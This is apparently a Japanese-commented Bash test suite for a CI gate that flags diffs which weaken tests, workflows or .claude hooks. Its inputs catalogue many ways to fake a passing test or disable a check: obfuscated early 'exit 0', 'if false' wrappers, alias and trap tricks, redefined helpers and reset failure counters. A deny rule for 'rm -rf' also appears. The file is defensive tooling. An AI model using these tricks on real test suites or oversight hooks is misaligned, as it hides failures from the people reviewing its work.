finds "シェルでないテストの確認を、字下げを除くヒアドキュメントに入れる" "今あるテストの確かめが" "sed -i \"1s/.*/print <<~'X';\n&\n  X/\" $T/fake.pl"
finds "シェルでないテストの、引用符の中の << のあとで合格にして終わる" "$EARLY" "sed -i '1s/.*/print \"<<E\";\nexit 0;\n&/' $T/fake.pl"
finds_exit "引用符の中の << のあとで合格にして終わる" "$EARLY" ': "<<E"'
finds_exit "行の途中から始まる注釈の << のあとで合格にして終わる" "$EARLY" ': # <<E'
# shellcheck disable=SC2016 # テストに書き込む文なので、ここでは展開しない
finds_exit "ビットシフトの << のあとで合格にして終わる" "$EARLY" ': $((1<<E))'
finds_exit "行をまたぐ引用符の中の << のあとで合格にして終わる" "$EARLY" $': "\n<<E"'
finds_exit "case の枝の ) のあとの、引用符の中の << のあとで合格にして終わる" "$EARLY" ": \$(case a in a) echo ')' ;; esac; echo '<<E')"
finds_exit "一部だけを引用符で囲んだ語で終わるヒアドキュメントのあとで合格にして終わる" "$EARLY" $'cat <<E\'F\'\nEF'
finds_exit "行の終わりの \\ で次の行とつながらないヒアドキュメントのあとで合格にして終わる" "$EARLY" $'cat <<\'E\'\na\\\nE'
finds_exit "配列の番号の中の << のあとで合格にして終わる" "$UNREADABLE" 'a[1<<E]=1'
# shellcheck disable=SC2016 # テストに書き込む文なので、ここでは展開しない
finds_exit "文の間違いがある \$( ) のあとのヒアドキュメントで合格にして終わる" "$UNREADABLE" ': $(fi) <<E'
finds_exit "\$( ) を閉じる行で終わるヒアドキュメントのあとで合格にして終わる" "$UNREADABLE" $': $(cat <<E\nE)'
finds "終わりの語の無いヒアドキュメントに、残りの確認を入れる" "$UNREADABLE" "sed -i \"3i cat >fake <<'X'\" $T/test-check-size.sh"
# shellcheck disable=SC2016 # テストに書き込む文なので、ここでは展開しない
finds_exit "入れ子の \${ } の中の引用符のあとの、注釈の << のあとで合格にして終わる" "$EARLY" ': ${a:-${b:-'"'}'"'}} # '"'"'} <<E'
# shellcheck disable=SC2016 # テストに書き込む文なので、ここでは展開しない
finds_exit "\$\$ のすぐあとの { のあとの、注釈の << のあとで合格にして終わる" "$EARLY" ': $${a # } <<E'
finds_exit "if のすぐあとに書いた計算式の << のあとで合格にして終わる" "$EARLY" 'if((1<<E)); then :; fi'
finds_exit "行をまたぐ引用符を閉じた行で合格にして終わる" "$EARLY" $': "\n<<E" ; exit 0; : "\n"'
for line in 'exit 0 || :' '! exit 0' 'if exit 0; then :; fi' '{ exit 00; }' 'exit "0" >/dev/null' $'exit \\\n    0' \
    ': \" ; exit 0; : \"' ": \$'\\'' ; exit 0; : ''" ': & \exit 0' 'exit 0 2>/dev/null' 'exit 2>/dev/null' \
    ": \"\$(echo \"'\")\"; exit 0; : ''" ": \$\$'a\\'; exit 0; : ''" 'A=1 exit' '"exit" 0' "e'xi't" \
    "\${none}exit 0" 'A=1 >/dev/null "exit" 0' 'exit 256' 'exit 25"6"' 'command -p "exit" 0' ": \"\$(exit 0)\"" \
    '<&-exit 0' ': ; >&-exit 0' '<&-"exit" 0' "\$1exit 0" "\$1\"exit\" 0" $'if ! :; then :\nelif "exit" 0; then :; fi'; do
    finds_added "${line//$'\n'/ } で合格にして終わる" "$EARLY" "$line"
done
for line in 'true; if false; then' 'if ! :; then' ': && while false; do' 'until true; do' 'case a in a) if false; then' $'if\nfalse; then'; do
    finds_added "${line//$'\n'/ } で続く行を動かなくする" "$EARLY" "$line"
done
for line in '[[ a#b =~ (a)#b ]]; exit 0 || :' $'[[ a =~ (a)#"b\n]] <<\'E\' #" ]] || :\nexit 0\nE' \
    $'[[ a =~ (a #b) ]]; exit 0 || :\ncase a in a) echo ]]; esac' $'a=(x)#b&&if\nfalse; then :; fi' \
    $'shopt -s extglob\n!(: #\'\n) <<E #\') || :\nexit 0\nE' $'shopt -s extglob\n!(cat <<E) || :\nexit 0\nE\n)' \
    $'shopt -s extglob\n!\\\n(: #\'\n) <<E #\') || :\nexit 0\nE'; do
    finds_added "${line//$'\n'/ } を、注釈か引用符の中と読まない" "$UNREADABLE" "$line"
done
finds "終わりの exit 0 をヒアドキュメントに入れ、前に exit 0 を書く" "今あるテストの行の順番が" \
    "printf '%s\n' 'exit 0' 'expect_deny main' \"cat >fake <<'E'\" 'exit 0' E >$T/test-ends-ok.sh"
MOVED="今あるテストの行の順番が変わっているか、行が新しい条件、繰り返し、関数などの中に入っています"
# 使い方: finds_inside <前に足す文> <後に足す文>   今ある確認の前と後に文を足す
finds_inside() {
    # shellcheck disable=SC2034 # run_change の eval が読む
    BEFORE=$1 AFTER=$2
    # shellcheck disable=SC2016 # 変数は、run_change の eval が展開する
    finds "今ある確認を「${1//$'\n'/ }」と「$2」の間に入れる" "$MOVED: expect_status 1 101" \
        'printf "%s\n" "$BEFORE" >before; printf "%s\n" "$AFTER" >after; sed -i -e "2r before" -e "4r after" $T/test-check-size.sh; rm before after'
}
finds_inside 'if [ a = b ]; then' 'fi'
finds_inside $'if [ a = b ]\nthen' 'fi'
finds_inside 'if :; then :; else' 'fi'
finds_inside 'if :; then :; elif :; then' 'fi'
finds_inside 'for i in; do' 'done'
finds_inside 'for ((i = 0; i < 0; i++)); do' 'done'
finds_inside 'while [ a = b ]; do' 'done'
finds_inside 'until [ a = a ]; do' 'done'
finds_inside 'select i in; do' 'done'
finds_inside 'case a in b)' ';; esac'
finds_inside 'unused() {' '}'
finds_inside 'function unused {' '}'
finds_inside 'unused() (' ')'
finds_inside '(' ')'
finds_inside '{' '} &'
finds_inside '[ a = b ] && {' '}'
finds_inside 'false &&' ''
finds_inside 'false |' ''
finds_inside "echo \\" ''
finds "テストの行を、行をまたぐ引用符の中に入れる" "$MOVED: bash run-all.sh" "sed -i \"s/.*/: '\n&\n'/\" $T/test-run-all.sh"
finds "合否を決める行を、確認の前にもう1つ足す" "$EARLY: finish" "sed -i '2a finish' $T/test-check-size.sh"
finds "確認の前に、変数を渡す exit を足す" "途中で合格にするか、合否を変えるおそれのあるコマンドが足されています: exit" "sed -i '2a exit \"\$bad\"' $T/test-check-size.sh"
finds "行をまたぐ確認に、いつも成り立つ条件を足す" "$MOVED: [ \"\$1\" = x" "sed -i 's/^    -o .*/    -o a = a \\\\\n&/' $T/test-shapes.sh"
finds "行をまたぐ [[ ]] に、いつも成り立つ条件を足す" "$MOVED: [[ \$1 = x" "sed -i 's/^    \$1 = z.*/    a = a ||\n&/' $T/test-shapes.sh"
finds "合否を決める行を、確認の前に移す" "$MOVED: finish" "sed -i -e '/^finish/d' -e '2a finish' $T/test-check-size.sh"
finds "繰り返しの中の確認を、新しい条件の中に入れる" "$MOVED: expect_deny \"\$o\"" \
    "sed -i 's/^    expect_deny \"\$o\"/    if [ a = b ]; then\n&\n    fi/' .claude/hooks/tests/test-guard-main.sh"
finds "今ある条件の途中に、else を足す" "$MOVED: expect_deny ci" "sed -i 's/^    expect_deny ci/    :\nelse\n&/' $T/test-shapes.sh"
finds "今ある条件に、別の条件を足す" "$MOVED: if" "sed -i '1a [ a = b ] \&\&' $T/test-shapes.sh"
# shellcheck disable=SC2016 # テストに書き込む文なので、ここでは展開しない
for line in '*) expect_deny b ;;' '[a-c]) expect_deny b ;;' '[[:alpha:]]) expect_deny b ;;' '[]a]) expect_deny b ;;' '[x|a]) expect_deny b ;;' '[!x]) expect_deny b ;;' 'b | a) expect_deny b ;;' '$2) expect_deny b ;;' 'b) ;;' 'b) : x ;;'; do
    # shellcheck disable=SC2034 # run_change の eval が読む
    ADDED=$line
    finds "case の今ある枝の前に、枝 $line を足す" "$MOVED: case" 'printf "%s\n" "$ADDED" >added; sed -i "/^case/r added" $T/test-shapes.sh; rm added'
done
finds "\$( ) の中の行を、新しい条件の中に入れる" "$MOVED: out=\$(" "sed -i 's/^    echo first/if [ a = b ]; then\n&\nfi/' $T/test-shapes.sh"
finds "\$( ) の中で、終わる行を前に移す" "$MOVED: out=\$(" "sed -i -e '/^    exit 0/d' -e 's/^    echo first/    exit 0\n&/' $T/test-shapes.sh"
finds "引用符の中の \$( ) の中の行を、新しい条件の中に入れる" "$MOVED: expect_eq" "sed -i 's/^    bash known.sh/if [ a = b ]; then\n&\nfi/' $T/test-shapes.sh"
finds "<( ) の中の行を、新しい条件の中に入れる" "$MOVED: mapfile" "sed -i 's/^    cat list/if [ a = b ]; then\n&\nfi/' $T/test-shapes.sh"
finds "bash -c に渡す文の中の行を、新しい条件の中に入れる" "$MOVED: bash -c" "sed -i 's/^    bash inner.sh.*/while [ a = b ]; do\n&\ndone/' $T/test-shapes.sh"
finds "bash -c に渡す文の中の行の順番を変える" "$MOVED: bash -c" "sed -i -e '/^    bash last.sh/d' -e 's/^    bash inner.sh.*/    bash last.sh\n&/' $T/test-shapes.sh"
finds "繰り返しが読む入力を、別のコマンドに読ませる" "$MOVED: while" "sed -i \"s/^input one/E\ncat >fake <<'E'\n&/\" $T/test-shapes.sh"
finds "bash に渡すヒアドキュメントの中の行を、新しい条件の中に入れる" "$MOVED: bash <<" "sed -i 's/^bash fed.sh/if [ a = b ]; then\n&\nfi/' $T/test-shapes.sh"
finds "テストを終わらせる関数を呼ぶ関数を、確認の前に呼ぶ" "$EARLY: wrap" "sed -i '2a wrap' $T/test-wraps.sh"
finds_exit "標準入力の文を実行するコマンドに、合格にして終わる文を渡す" "$EARLY" ". /dev/stdin <<'E'"
UNSEEN="途中で合格にするか、合否を変えるおそれのあるコマンドが足されています"
# shellcheck disable=SC2016 # テストに書き込む文なので、ここでは展開しない
check_lines "実行する内容か合否を変えるコマンドを足す" "$UNSEEN" \
    'eval "exit 0"' $'cat >f <<\'E\'\nexit 0\nE\n. ./f' $'e=exit\n$e 0' '$a"exit" 0' 'command -- "exit" 0' '"$@" 0' \
    '{exit,0}' 'e*t 0' $'z=0\nexit "$z"' 'exit $((1 - 1))' 'set -n' 'set -o noexec' 'set -t' $'shopt -s expand_aliases\nalias x=exit' \
    'BASH_ALIASES[x]=exit' "trap '\$e 0' EXIT" 'trap "$x" EXIT' 'trap false DEBUG' "trap 'FAILED=0' EXIT" 'exec cat x' 'exec 255</dev/null' \
    'unset -f expect_status' 'A=1 $e 0' 'A=$(echo a b) $e 0' '</dev/null $e 0' 'if $e 0; then :; fi' ': && $e 0' '( $e 0 )' '`echo exit` 0' \
    'builtin eval x' 'command -p . ./f' 'source ./f' ': >"$0"' 'sed -i 5d "${BASH_SOURCE[0]}"' \
    'bad=0' 'FAILED=0' 'CASE=x' '((bad = 0))' 'bad=$((bad - 1))' 'declare bad=0' 'printf -v bad 0' 'read -r bad <<<0' $'ba\\\nd=0' \
    '>/dev/null FAILED=0' 'A=1 >/dev/null declare bad=0' '((--bad))' 'function f { $e 0; }' 'time -p $e 0' 'command builtin eval x' \
    'shopt -so noexec' 'FAILED[0]=0' 'A=1 FAILED[0]=0' '((bad >>= 1))' '((bad ^= 1))' '((bad += -1))' 'bad=$((bad + -1))' 'a[bad=0]=1' \
    ': "${x:bad=0}"' '[[ bad=0 -eq 0 ]]' $'e=\'bad=0\'\n((e))' $'n=bad\nprintf -v "$n" 0' $'n=bad\ndeclare "$n=0"' $'n=bad\nread -r "$n" <<<0' $'n=bad\n(($n = 0))'
finds "終わりより前で、合否の変数を終了コードにして終わる" "$UNSEEN: exit" "sed -i 's/^expect_deny main/&\n: || exit \"\$bad\"/' $T/test-quoted.sh"
ADDED_LINE="今あるシェルのテストに、行が足されています"
adds "確認の入力を入れた変数を空にする" "sed -i '/^for n/i names=()' $T/test-inputs.sh"
adds "確認の入力を入れた変数を、別の書き方で変える" "sed -i '/^for n/i declare -n more=names\nmore=()' $T/test-inputs.sh"
finds "注釈だけの行を足す" "$ADDED_LINE: # 説明" "sed -i '2i # 説明' $T/test-inputs.sh"
finds "続きの行の間に注釈を足す" "$ADDED_LINE: # 説明" "sed -i '/^    a/i # 説明' $T/test-inputs.sh"
finds "続きの行の間に空行を足す" "$ADDED_LINE: " "sed -i '/^    a/i \\\\' $T/test-inputs.sh"
finds "今ある行の順番を変える" "(test-added)" "sed -i '3{h;d};4G' $T/test-inputs.sh"
finds "今ある行の終わりに文字を足す" "$ADDED_LINE: expect_eq a b" "sed -i 's/^expect_eq a .*/expect_eq a b \\\\/' $T/test-inputs.sh"
finds "テストの共通の処理に行を足す" "$ADDED_LINE: more=1" "sed -i '1i more=1' $T/lib-size.sh"
finds "tests のフォルダの外にあるテストに行を足す" "$ADDED_LINE: more=1" "sed -i '1i more=1' .claude/scripts/ci-tool-signature/test-sign.sh"
adds "集計の道具のテストに行を足す" "sed -i '1i more=1' .claude/scripts/usage/tests/test-report.sh"
AFTER="合否を決める最後の行より後ろに、行があります"
finds "合否を決める行を、今ある確認より前に移す" "$AFTER: expect_deny main" "sed -i '2{h;d};3G' $T/test-quoted.sh"
finds "合否を決める行の後ろに、コマンドを足す" "$AFTER: true" "echo true >>$T/test-check-size.sh"
finds "等号で比べる行で終わるテストの、合否の変数を変える" "$UNSEEN: fail=0" "sed -i '1i fail=0' $T/test-equals.sh"
REPLACES="今あるテストが使うコマンドを置き換える関数が足されています"
finds_added "共通の処理が定義した関数を、テストの中で定義し直す" "$REPLACES: finish" 'finish() { echo; }'
finds_added "function の書き方で、関数を定義し直す" "$REPLACES: expect_status" 'function expect_status { :; }'
finds_added "共通の処理だけが使うコマンドを、テストの中で関数で置き換える" "$REPLACES: bash" 'bash() { :; }'
finds "共通の処理が使うコマンドを、関数で置き換える" "$REPLACES: bash" "echo 'bash() { :; }' >>$T/lib-size.sh"
LEAVES="今ある関数か繰り返しの途中で抜ける行が足されています"
finds "今ある関数の途中で、条件を付けて抜ける" "$LEAVES" "sed -i 's/^    bash .*/    [ -z \"\$2\" ] || return 0\n&/' $T/lib-size.sh"
finds "今ある繰り返しの途中で、条件を付けて次に進む" "$LEAVES" "sed -i 's/^    expect_deny .*/    [ -z \"\$o\" ] || continue\n&/' .claude/hooks/tests/test-guard-main.sh"
finds "シェルでないテストの確認を、空白のあとに語を書いたヒアドキュメントに入れる" "今あるテストの確かめが" "sed -i \"1s/.*/print << 'X';\n&\nX/\" $T/fake.pl"
finds_exit "UTF-8 でないバイトで終わるヒアドキュメントのあとで合格にして終わる" "$UNREADABLE" $'cat <<\351\n\350\ncat <<\'E\'\n\351'
finds_exit "制御文字を含む語のヒアドキュメントのあとで合格にして終わる" "$UNREADABLE" $'cat <<E\001\nE\001'
finds "tests のフォルダの外にあるテストの確認を動かなくする" "$EARLY" \
    "sed -i -e '1i if false; then' -e '\$a fi' .claude/scripts/ci-tool-signature/test-sign.sh"
finds "検査のスクリプトの行を動かなくする" "検査を飛ばすか外す書き方が足されています: if false; then" \
    "sed -i -e '2i if false; then' -e '\$a fi' $S"

if want "このリポジトリのシェルのテストは、どれも終わりまで読み取れる"; then
    git reset -q --hard "$BASE"
    mkdir "$T/real"
    root="$(dirname "$SCRIPT")/../.."
    n=0
    while IFS= read -r -d '' f; do
        n=$((n + 1))
        cp "$root/$f" "$T/real/$n-${f##*/}"
    done < <(cd "$root" && find .github .claude -path .claude/worktrees -prune -o \( -path '*/tests/*' -o -name 'test-*' \) ! -path '*/fixtures/*' -name '*.sh' -print0 2>/dev/null)
    git add -A
    git commit -q -m real
    real_base=$(git rev-parse HEAD)
    perl -i -ne 'push @l, $_; if (eof) { splice @l, -2, 0, "exit 0\n"; print @l; @l = () }' "$T"/real/*.sh
    git add -A
    git commit -q -m change
    OUT=$(GATE_BASE_REF="$real_base" bash "$SCRIPT" diff "$(git rev-parse HEAD)" 2>&1)
    missed=""
    for f in "$T"/real/*.sh; do grep -qF -- "$f: $EARLY: exit 0" <<<"$OUT" || missed+=" ${f##*/}"; done
    expect_eq "後半に足した exit 0 を見落とすテスト" "$missed" ""
    expect_eq "読み取れないテスト" "$(grep -F "$UNREADABLE" <<<"$OUT")" ""
    if [ "$n" -gt 50 ]; then ok "調べたテストは $n 本"; else ng "調べたテストが $n 本しか無い"; fi
fi

echo "検査を弱めない変更を通す:"
passes "アプリのコードだけを変える" "echo '// x' >>backend/main.go"
passes "検査のジョブと手順を足す" \
    "printf '      - name: More\n        run: bash more.sh\n  extra:\n    steps:\n      - name: X\n        run: bash x.sh\n' >>$W"
passes "最後の2つが同じ名前のジョブの最後に、別の名前の手順を足す" "sed -i 's/^    timeout-minutes: 10/      - name: More\n        run: bash more.sh\n&/' $L"
passes "最後の2つが同じ名前のジョブの最後に、同じ名前の手順を足す" "sed -i 's/^    timeout-minutes: 10/      - name: Check\n        run: bash more.sh\n&/' $L"
passes "最後の2つが同じ名前のジョブの最後に、名前に番号の付いた手順を足す" "sed -i 's/^    timeout-minutes: 10/      - name: Check #2\n        run: bash more.sh\n&/' $L"
passes "途中に同じ名前の手順があるジョブの最後に、手順を足す" "printf '      - name: More\n        run: bash more.sh\n' >>$M"
passes "ジョブの最後に、時間の上限から書き始めた手順を足す" "printf '      - timeout-minutes: 5\n        run: bash more.sh\n' >>$M"
passes "ワークフローの設定が続くジョブの最後に、同じ名前の手順を足す" "sed -i 's/^        run: bash f.sh/&\n      - name: Check\n        run: bash more.sh/' $L"
passes "手順の1行目から、失敗を無視する書き方だけを外す" "sed -i 's/loose.sh || true/loose.sh/' $M"
passes "検査の対象のフォルダを足す" "sed -i \"s/^              - 'app.*/&\n              - 'lib\/**'/\" $W"
passes "アクションと道具の版を上げる" "sed -i 's/@1\{40\} # v1/@$(printf '2%.0s' {1..40}) # v2/; s/26.1.0/26.2.0/' $W"
passes "時間の上限を変える" "sed -i 's/timeout-minutes: 10/timeout-minutes: 20/' $W"
passes "注釈だけを変える" "sed -i 's/^# 大きさ/# ファイルの大きさ/' $S"
passes "スクリプトの案内の文を変える" "sed -i 's/決まりの中です/上限の中です/' $S"
passes "失敗を無視する書き方だけを外す" "sed -i 's/known.sh || true/known.sh/' $W"
passes "流すテストの一覧に1本を足す" "sed -i 's|^TESTS=(|&\n    .github/scripts/tests/test-new.sh|' $R"
passes "画面に出す文からファイルの名前を消す" "sed -i 's/: summary.json//' $R"
passes "失敗にする条件を足す" "printf 'if [ \"\$size\" -lt 0 ]; then\n    exit 1\nfi\n' >>$S"
adds "テストの確かめを足す" "sed -i 's/^expect_status 0 100/&\nexpect_status 1 500/' $T/test-check-size.sh"
adds "1行だけのテストに、同じコマンドの確認を足す" "echo 'bash more.sh' >>$T/test-run-all.sh"
adds "今ある構文の中と、新しい構文の中に、確認を足す" "sed -i -e 's/^    expect_deny ci/&\n    expect_deny more\nelse\n    expect_deny local/' \
    -e 's/^a) .*/&\nb) expect_deny b ;;/' -e 's/^echo one/&\necho two/' -e 's/^for o in x.*/&\n    z \\\\/' -e 's/^    expect_deny \"\$o\"/&\n    expect_allow \"\$o\"/' \
    -e 's/^    cat list/&\n    if [ -n \"\$o\" ]; then echo \"more\"; fi/' -e 's/^input one/&\ninput two/' -e 's/^    \"one\"/&\n    \"more\"/' -e 's/^    bash inner.sh.*/&\n    bash more.sh/' -e 's/^bash fed.sh/&\nbash more.sh/' -e '\$i more() (\n    bash known.sh\n)\nmore() {\n    if [ a = b ]; then expect_deny n; fi\n}\nfor n in 1 2; do more \"\$n\"; done' $T/test-shapes.sh"
adds "確かめを足し、偽のコマンドに exit 0 を書く" "sed -i \"s/^expect_status 0 100/&\ncat >fake <<'E'\nexit 0\nE\nexpect_status 1 500/\" $T/test-check-size.sh"
adds "字下げした終わりの語のヒアドキュメントと \$( ) の中のヒアドキュメントに、exit 0 を書く" \
    "printf '%s\n' \"cat >fake <<-'END-1'\" \$'\texit 0' \$'\tEND-1' \"x=\\\$(cat <<'E'\" 'exit 0' 'E' ')' >>$T/lib-size.sh"
adds "ヒアドキュメントの形の文字列があるテストの後半で、偽のコマンドに exit 0 を書く" \
    "sed -i \"s/^exit/cat >fake <<'E'\nexit 0\nE\n&/\" $T/test-quoted.sh"
adds "丸括弧の中の、終わりの語で始まる行があるヒアドキュメントに、exit 0 を書く" \
    "printf '%s\n' '(' \"cat >fake <<'S'\" 'STATE=\$(cat)' 'exit 0' 'S' ')' >>$T/lib-size.sh"
passes "シェルでないテストのヒアドキュメントに、exit 0 を書く" "sed -i \"1s/.*/print <<'S';\nexit 0\nS\n&/\" $T/fake.pl"
adds "引用符の中のヒアドキュメントに、exit 0 を書く" \
    "printf '%s\n' \"bash -c 'cat >fake <<\\\"E\\\"\" 'exit 0' 'E' \"chmod +x fake'\" >>$T/lib-size.sh"
adds "0 のほかで終わる行と、注釈と、変数の名前に exit を書く" \
    "printf '%s\n' 'expect_deny a # exit 0' ': || exit 1' ': || exit \"\$bad\"' 'exit_code=0' >>.claude/hooks/tests/test-guard-main.sh"
adds "確認する文の引用符の中に、exit 0 と if false を書く" \
    "printf '%s\n' 'expect_deny \"true; if false; then exit 0; fi\"' >>.claude/hooks/tests/test-guard-main.sh"
# shellcheck disable=SC2016 # テストに書き込む文なので、ここでは展開しない
check_lines "ふつうの文を足す" "" \
    'expect_deny x "$(bash "$SCRIPT" a)"' 'OUT=$("$SCRIPT" a)' "trap 'rm -rf \"\$WORK\"' EXIT" 'exec 3>"$x"' 'exec >/dev/null 2>&1' \
    'unset FAKE_SQL_ERROR' 'set -- "$@"' 'set -uo pipefail' 'more() { [ -n "$1" ] || return 1; }' 'for f in "$W"/*; do [ -f "$f" ] || continue; done' \
    'case "$x" in "$W"/*) ok a ;; esac' $'a=(\n"$x"\n"$y"\n)' '>"$f"' 'A="$x" B=$(date +%s) bash "$SCRIPT"' "bash -c 'eval \"\$1\"' x" '((n++))' \
    'HERE=$(cd "$(dirname "$0")" && pwd)' "awk '{print \$0}' x" 'FAILED=1' 'FAILED=$((FAILED + 1))' '[[ $x =~ a ]] && ok b' 'command -v jq >/dev/null' 'while IFS= read -r l; do :; done <"$f"' \
    '((bad += 1))' 'read -r a b <<<"$x"' 'printf -v x "%s" "$y"' 'mapfile -t a < <(ls)' 'export A="$x"' '((n = n + 1))'
adds "合否の変数でない変数に、コマンドの出力を入れて確認する" "sed -i '1i out=\$(date)\n[ -n \"\$out\" ]' $T/test-equals.sh"
passes "ふつうの新しいワークフローを足す" \
    "printf 'name: N\n\"on\": push\njobs:\n  a:\n    name: Other\n    steps:\n      - run: ls\n' >.github/workflows/new.yaml"
passes "禁止する操作を足す" "sed -i 's/\"Bash(rm -rf \*)\"/&, \"Bash(x)\"/' .claude/settings.json"
passes "フックの登録を足す" "sed -i 's/\"PreToolUse\"/\"Stop\": [{\"hooks\": [{\"type\": \"command\", \"command\": \"x\"}]}], &/' .claude/settings.json"
passes "スキルの説明を直す" "echo '4. 次へ進む' >>.claude/skills/ship-it/SKILL.md; sed -i 's/手順の説明/x/' .claude/skills/other/SKILL.md"
passes "ふつうのスキルを足す" "mkdir -p .claude/skills/new; printf '%s\n' '---' 'name: new' 'description: /code-review のあとに使う' '---' x >.claude/skills/new/SKILL.md"
passes "ふつうのスキルに説明の文書を足す" "echo x >.claude/skills/ship-it/extra.md"
passes "ふつうの補助役を足す" "printf '%s\n' '---' 'name: helper' 'description: x-reviewer を手伝う' '---' x >.claude/agents/helper.md"
passes "フックが出す文を直す" "sed -i 's/を止めます/は使えません/' .claude/hooks/guard-main.sh"
adds "フックの止める条件とテストを足す" "printf 'if [ \"\$1\" = release ]; then\n    exit 2\nfi\n' >>.claude/hooks/guard-main.sh; echo 'expect_deny release' >>.claude/hooks/tests/test-guard-main.sh"
passes "今あるシェルのテストの注釈と空行を消す" "sed -i -e '2d' -e '/^\$/d' $T/test-inputs.sh"
passes "シェルでないテストに行を足す" "sed -i '1i print 1;' $T/fake.pl"
passes "フックとテストを足す" "echo 'exit 0' >.claude/hooks/new.sh; echo 'expect_deny x' >.claude/hooks/tests/test-new.sh"
passes "合否を決めないワークフローを直す" "sed -i 's/sync.sh/sync2.sh/' .github/workflows/sync-labels.yaml"
passes "合否を決めないワークフローの、動く条件に関わらない行を直す" "sed -i 's/update.sh/update2.sh/' .github/workflows/update-pr-branches.yaml"
passes "集計の道具を直す" "sed -i 's/集計/合計/' .claude/scripts/usage/report.pl; echo 'my \$u = \"https://known.example/b\";' >>.claude/scripts/usage/report.pl"
passes "GitHub から読むスクリプトを足す" "mkdir -p .claude/scripts/ship/tests; printf 'gh pr view 1 --json state\ngh api repos/x/y/pulls --paginate\n' >.claude/scripts/ship/new.sh; echo 'bash ../new.sh' >.claude/scripts/ship/tests/test-new.sh"
passes "外へ送るコマンドの名前を、注釈と案内の文に書く" "printf '# curl https://new.example/a で送る\n' >>$S; echo 'echo \"gh pr merge は使えません\" >&2' >>.claude/hooks/guard-main.sh"
passes "説明の文書とアプリのコードを一緒に変える" "echo x >.github/README.md; echo '// x' >>backend/main.go"

echo "変える前のテストを流す:"
old "上限の数をテストと一緒に緩めると落ちる" 1 "test-check-size.sh: 変える前のテストを" \
    "sed -i 's/limit=100/limit=1000/' $S; sed -i 's/expect_status 1 101/expect_status 1 1001/' $T/test-check-size.sh"
old "テストの共通の処理をいつも合格にすると落ちる" 1 "1 本のうち 1 本が落ちました" \
    "sed -i 's/limit=100/limit=1000/' $S; sed -i 's/exit \"\$bad\"/exit 0/' $T/lib-size.sh"
old "テストに確かめを足しただけなら通る" 0 "変える前のテスト 1 本が、すべて通りました" \
    "sed -i 's/^expect_status 0 100/&\nexpect_status 1 500/' $T/test-check-size.sh"
old "テストを変えていなければ流さない" 0 "今あるテストを変えていません" "echo '// x' >>backend/main.go"

if want "調べられないときは合格にしない"; then
    git reset -q --hard "$BASE"
    bash "$SCRIPT" diff main >/dev/null 2>&1
    expect_eq "SHA でない引数" "$?" 2
    bash "$SCRIPT" other "$BASE" >/dev/null 2>&1
    expect_eq "知らないサブコマンド" "$?" 2
    bash "$SCRIPT" diff 0123456789012345678901234567890123456789 >/dev/null 2>&1
    expect_eq "無いコミット" "$?" 2
fi

cd / || exit 1
finish_tests
